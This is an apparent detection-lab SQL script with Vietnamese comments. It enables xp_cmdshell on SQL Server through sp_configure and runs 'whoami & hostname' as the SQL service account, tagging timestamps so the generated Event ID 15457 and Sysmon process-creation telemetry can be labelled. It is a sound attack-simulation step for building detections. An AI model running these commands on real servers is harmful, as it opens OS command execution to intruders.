-- enable_xp_cmdshell_15457.sql - Kich ban 3, pha P3: bat xp_cmdshell. Lab co lap.
-- Tien de: phien da o quyen sysadmin (P2, xem README.md); SVC_HIS_Database thuong se bi tu choi sp_configure.
-- Telemetry: 15457 (moi lan sp_configure) + Sysmon 1 (sqlservr.exe sinh cmd.exe = chu ky SC3-V1).
-- Provenance: NetSPI PowerUpSQL, Microsoft Learn, Atomic Red Team T1059.003. Xem docs/PROVENANCE_detection_rules.md.
-- SELECT SYSUTCDATETIME() truoc/sau de gan nhan .evtx.

SELECT SYSUTCDATETIME() AS P3_BatDau;
GO

-- 1. Mo advanced options (sinh Event ID 15457 lan 1)
EXEC sp_configure 'show advanced options', 1;
RECONFIGURE;
GO

-- 2. Bat xp_cmdshell (sinh 15457 lan 2 - ban ghi SC3-V1 bat)
EXEC sp_configure 'xp_cmdshell', 1;
RECONFIGURE;
GO

-- 3. Chay thu 1 lenh OS: sqlservr.exe sinh cmd.exe -> Sysmon Event ID 1 (chu ky SC3-V1)
--    whoami xac nhan chay duoi service account cua SQL
EXEC xp_cmdshell 'whoami & hostname';
GO

SELECT SYSUTCDATETIME() AS P3_KetThuc;
GO